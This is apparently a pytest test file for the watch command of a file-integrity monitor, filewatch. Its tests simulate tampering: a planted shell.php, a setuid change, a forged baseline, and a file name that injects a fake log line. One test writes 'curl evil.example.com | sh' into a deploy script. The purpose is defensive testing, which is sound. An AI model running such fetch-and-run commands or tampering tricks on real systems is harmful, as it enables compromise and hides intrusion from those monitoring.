"""The watch command. In most tests the attacker acts while the watcher sleeps."""

import json
import os
import signal
import subprocess
import sys
import time

import pytest

from filewatch import cli, scan
from filewatch.watch import Watcher

KEY = "ab" * 32  # a fake key, so that no real one is ever committed


@pytest.fixture
def site(tmp_path):
    root = tmp_path / "site"
    (root / "logs").mkdir(parents=True)
    (root / "app.conf").write_text("debug = false\n")
    (root / "deploy.sh").write_text("echo deploy\n")
    (root / "deploy.sh").chmod(0o755)
    (root / "logs" / "app.log").write_text("started\n")
    return root


@pytest.fixture
def saved(site, tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("FILEWATCH_KEY", KEY)
    path = tmp_path / "site.baseline"
    assert cli.main(["baseline", str(site), "-o", str(path)]) == cli.EXIT_OK
    capsys.readouterr()
    return path


@pytest.fixture(autouse=True)
def restore_sigterm():
    before = signal.getsignal(signal.SIGTERM)
    yield
    signal.signal(signal.SIGTERM, before)


@pytest.fixture
def watch(saved, monkeypatch, capsys):
    """Run one step in every pause, then press Ctrl+C. Returns the events of each scan."""

    def _watch(*steps, options=()):
        remaining = list(steps)

        def sleep(_seconds):
            if not remaining:
                raise KeyboardInterrupt
            remaining.pop(0)()

        with monkeypatch.context() as patch:
            patch.setattr(cli.time, "sleep", sleep)
            code = cli.main(["watch", str(saved), *options])

        events = [json.loads(line) for line in capsys.readouterr().out.splitlines()]
        assert (events[0]["event"], events[-1]["event"]) == ("started", "stopped")
        scans = [[]]
        for event in events[1:-1]:
            scans[-1].append(event)
            if event["event"] == "scan":
                scans.append([])
        assert scans.pop() == []
        assert len(scans) == len(steps) + 1
        return code, scans

    return _watch


def short(events):
    """What a scan reported, without its summary and without the details."""
    return [
        (event["event"], *([event["change"]] if "change" in event else []), event["path"])
        for event in events[:-1]
    ]


def nothing():
    pass


def test_every_quiet_scan_is_logged(watch):
    # Silence must not look like "all is well".
    code, scans = watch(nothing, nothing)
    assert code == cli.EXIT_OK
    for events in scans:
        (summary,) = events
        assert summary["status"] == "unchanged"
        assert (summary["changes"], summary["problems"], summary["ignored"]) == (0, 0, 0)
        assert summary["time"].endswith("+00:00")


def test_a_change_is_reported_once_and_stays_open(watch, site):
    code, scans = watch(lambda: (site / "shell.php").write_text("evil"), nothing)
    assert [short(events) for events in scans] == [[], [("change", "added", "shell.php")], []]
    assert [events[-1]["changes"] for events in scans] == [0, 1, 1]
    assert [events[-1]["status"] for events in scans] == ["unchanged", "changed", "changed"]
    assert code == cli.EXIT_CHANGED


def test_the_details_of_a_change_are_logged(watch, site):
    _, scans = watch(lambda: (site / "deploy.sh").chmod(0o4755))
    event = scans[1][0]
    assert (event["change"], event["path"]) == ("permissions", "deploy.sh")
    assert (event["before"]["mode"], event["after"]["mode"]) == ("0755", "4755")
    assert event["before"]["sha256"] == event["after"]["sha256"]


def test_a_second_edit_of_the_same_file_is_reported_again(watch, site):
    config = site / "app.conf"
    _, scans = watch(lambda: config.write_text("one"), lambda: config.write_text("two"))
    assert short(scans[1]) == short(scans[2]) == [("change", "modified", "app.conf")]
    assert scans[1][0]["after"]["sha256"] != scans[2][0]["after"]["sha256"]


def test_change_made_before_the_start_is_found_by_the_first_scan(watch, site):
    (site / "app.conf").write_text("debug = true\n")
    _, scans = watch()
    assert short(scans[0]) == [("change", "modified", "app.conf")]


def test_undoing_a_change_is_logged_too(watch, site):
    # An attacker who cleans up afterwards still leaves both events in the log.
    shell = site / "shell.php"
    code, scans = watch(lambda: shell.write_text("evil"), shell.unlink)
    assert short(scans[1]) == [("change", "added", "shell.php")]
    assert short(scans[2]) == [("restored", "shell.php")]
    assert scans[2][-1]["changes"] == 0
    assert code == cli.EXIT_OK


def test_deleting_a_modified_file_does_not_restore_it(watch, site):
    config = site / "app.conf"
    _, scans = watch(lambda: config.write_text("evil"), config.unlink)
    assert short(scans[2]) == [("change", "removed", "app.conf")]
    assert scans[2][-1]["changes"] == 1


def test_undoing_only_the_content_does_not_restore_the_item(watch, site):
    script = site / "deploy.sh"

    def attack():
        script.write_text("curl evil.example.com | sh\n")
        script.chmod(0o4755)

    def undo_content():
        script.write_text("echo deploy\n")
        script.chmod(0o4755)  # writing as a normal user clears the setuid bit

    _, scans = watch(attack, undo_content)
    assert short(scans[1]) == [
        ("change", "modified", "deploy.sh"),
        ("change", "permissions", "deploy.sh"),
    ]
    assert short(scans[2]) == [("change", "permissions", "deploy.sh")]
    assert scans[2][-1]["changes"] == 1


def test_hiding_a_changed_file_does_not_end_the_alarm(watch, site, monkeypatch):
    # The attack: change a file in a folder, then make the folder unreadable.
    # Permission bits do not stop root, so the error is made here instead.
    real_open = os.open
    locked = []

    def guarded_open(path, *args, **kwargs):
        if path in locked:
            raise PermissionError(13, "Permission denied", path)
        return real_open(path, *args, **kwargs)

    monkeypatch.setattr(scan.os, "open", guarded_open)
    code, scans = watch(
        lambda: (site / "logs" / "app.log").write_text("evil"),
        lambda: locked.append("logs"),
        nothing,
        locked.clear,
    )

    assert short(scans[1]) == [("change", "modified", "logs/app.log")]
    assert short(scans[2]) == [("problem", "logs")]
    assert short(scans[3]) == []  # the same problem is not repeated, but the summary counts it
    for events in scans[2:4]:
        assert events[-1]["status"] == "incomplete"
        assert (events[-1]["changes"], events[-1]["problems"]) == (1, 1)
    # Readable again, and it was never put back: still open, and not a new alarm.
    assert short(scans[4]) == []
    assert (scans[4][-1]["status"], scans[4][-1]["changes"]) == ("changed", 1)
    assert code == cli.EXIT_CHANGED


def test_a_problem_that_comes_back_is_reported_again(site):
    away = site.with_name("away")
    watcher = Watcher(str(site), scan.scan(str(site)).entries, [])
    for _ in range(2):
        site.rename(away)
        status, (problem, _summary) = watcher.scan()
        assert (status, problem["event"], problem["path"]) == ("incomplete", "problem", ".")
        assert problem["reason"] == "No such file or directory"
        away.rename(site)
        assert watcher.scan()[0] == "unchanged"


def test_missing_folder_does_not_end_the_watch(watch, site):
    away = site.with_name("away")
    code, scans = watch(
        lambda: (site / "shell.php").write_text("evil"),
        lambda: site.rename(away),
        lambda: away.rename(site),
    )
    assert short(scans[2]) == [("problem", ".")]
    assert (scans[2][-1]["status"], scans[2][-1]["changes"]) == ("incomplete", 1)
    # The files are back. The shell was reported before, and nothing was ever "removed".
    assert short(scans[3]) == []
    assert code == cli.EXIT_CHANGED


def test_exit_code_when_the_last_scan_was_incomplete(watch, site):
    code, _ = watch(lambda: site.rename(site.with_name("away")))
    assert code == cli.EXIT_INCOMPLETE


def test_folder_swapped_for_a_symlink_to_a_clean_copy(watch, site):
    def swap():
        site.rename(site.with_name("clean-copy"))
        site.symlink_to("clean-copy")

    _, scans = watch(swap)
    assert short(scans[1]) == [("problem", ".")]
    assert scans[1][-1]["status"] == "incomplete"


def test_replacing_the_baseline_does_not_affect_a_running_watcher(watch, site, saved):
    def attack():
        (site / "shell.php").write_text("evil")
        saved.write_text("filewatch-baseline-v1 forged\n{}")

    _, scans = watch(attack)
    assert short(scans[1]) == [("change", "added", "shell.php")]


def test_ignored_changes_are_counted_and_not_logged(watch, site):
    def grow():
        with (site / "logs" / "app.log").open("a") as log:
            log.write("more\n")

    code, scans = watch(grow, options=["--ignore", "logs/*.log"])
    assert short(scans[1]) == []
    assert (scans[1][-1]["status"], scans[1][-1]["ignored"]) == ("unchanged", 1)
    assert code == cli.EXIT_OK


def test_first_line_records_the_settings(saved, site, monkeypatch, capsys):
    # A blind spot should be visible to whoever reads the log.
    def stop(_seconds):
        raise KeyboardInterrupt

    monkeypatch.setattr(cli.time, "sleep", stop)
    cli.main(["watch", str(saved), "--interval", "5", "--ignore", "logs/", "--ignore", "**/*.tmp"])
    first = json.loads(capsys.readouterr().out.splitlines()[0])
    assert first["root"] == str(site)
    assert (first["interval"], first["ignore"]) == (5, ["logs", "**/*.tmp"])
    assert first["baseline_created"]


def test_file_name_cannot_add_a_line_to_the_log(watch, site):
    evil = '\n{"event": "scan", "status": "unchanged"}\x1b[2K\r'
    _, scans = watch(lambda: (site / evil).touch())
    # The watch fixture parsed every line as JSON, so the fake line would be its own event.
    assert short(scans[1]) == [("change", "added", evil)]
    assert scans[1][-1]["status"] == "changed"


def test_stopping_during_the_first_scan_is_not_a_pass(saved, monkeypatch, capsys):
    def interrupted(_root):
        raise KeyboardInterrupt

    monkeypatch.setattr("filewatch.check.scan", interrupted)
    assert cli.main(["watch", str(saved)]) == cli.EXIT_INCOMPLETE
    events = [json.loads(line)["event"] for line in capsys.readouterr().out.splitlines()]
    assert events == ["started", "stopped"]


def test_edited_baseline_is_refused(saved, capsys):
    saved.write_text(saved.read_text().replace("app.conf", "app.c0nf"))
    assert cli.main(["watch", str(saved)]) == cli.EXIT_UNTRUSTED
    captured = capsys.readouterr()
    assert captured.out == ""
    assert "wrong signature" in captured.err


@pytest.mark.parametrize("interval", ["0", "-5", "1.5", "nan", "inf", "soon", "", "86401"])
def test_bad_interval_is_a_usage_error(saved, capsys, interval):
    # 0 would scan without a pause, and nan would crash the sleep after the first scan.
    with pytest.raises(SystemExit) as stopped:
        cli.main(["watch", str(saved), f"--interval={interval}"])
    assert stopped.value.code == cli.EXIT_USAGE
    assert "whole number from 1 to 86400" in capsys.readouterr().err


def test_bad_pattern_is_a_usage_error(saved, capsys):
    assert cli.main(["watch", str(saved), "--ignore", "../other"]) == cli.EXIT_USAGE
    assert capsys.readouterr().out == ""


# The tests below start a real process, because signals and closed pipes cannot be faked well.


def start(saved, stdout):
    command = [sys.executable, "-m", "filewatch", "watch", str(saved), "--interval", "1"]
    # With this variable set, Python never buffers, and a missing flush would go unnoticed.
    env = {name: value for name, value in os.environ.items() if name != "PYTHONUNBUFFERED"}
    return subprocess.Popen(  # noqa: S603  the command is fixed
        command, stdout=stdout, stderr=subprocess.PIPE, text=True, env=env
    )


@pytest.mark.parametrize("stop", [signal.SIGTERM, signal.SIGINT])
def test_real_process_finds_a_change_and_logs_its_stop(saved, site, stop):
    process = start(saved, subprocess.PIPE)
    try:
        # readline returns as soon as a line is flushed, while the watcher is still running.
        first = [json.loads(process.stdout.readline()) for _ in range(2)]
        assert [event["event"] for event in first] == ["started", "scan"]
        (site / "shell.php").touch()  # one step, so a scan cannot see it half written
        change = json.loads(process.stdout.readline())
        while change["event"] == "scan":  # it may have scanned just before the attack
            change = json.loads(process.stdout.readline())
        assert (change["change"], change["path"]) == ("added", "shell.php")
        assert json.loads(process.stdout.readline())["status"] == "changed"
        process.send_signal(stop)
        out, err = process.communicate(timeout=10)
    finally:
        process.kill()
    assert json.loads(out.splitlines()[-1])["event"] == "stopped"
    assert (process.returncode, err) == (cli.EXIT_CHANGED, "")


def test_full_disk_ends_the_watch_with_an_error(saved):
    if not os.path.exists("/dev/full"):
        pytest.skip("only Linux has /dev/full")
    with open("/dev/full", "w") as full:
        process = start(saved, full)
        try:
            _, err = process.communicate(timeout=10)
        finally:
            process.kill()
    assert process.returncode == cli.EXIT_INCOMPLETE
    assert err == "filewatch: stopped, cannot write the log: No space left on device\n"


def test_closed_pipe_ends_the_watch_with_an_error(saved):
    process = start(saved, subprocess.PIPE)
    try:
        process.stdout.readline()
        process.stdout.close()
        deadline = time.monotonic() + 10
        while process.poll() is None and time.monotonic() < deadline:
            time.sleep(0.05)
        err = process.stderr.read() if process.poll() is not None else "still running"
    finally:
        process.kill()
    assert err == "filewatch: stopped, cannot write the log: Broken pipe\n"
    assert process.returncode == cli.EXIT_INCOMPLETE
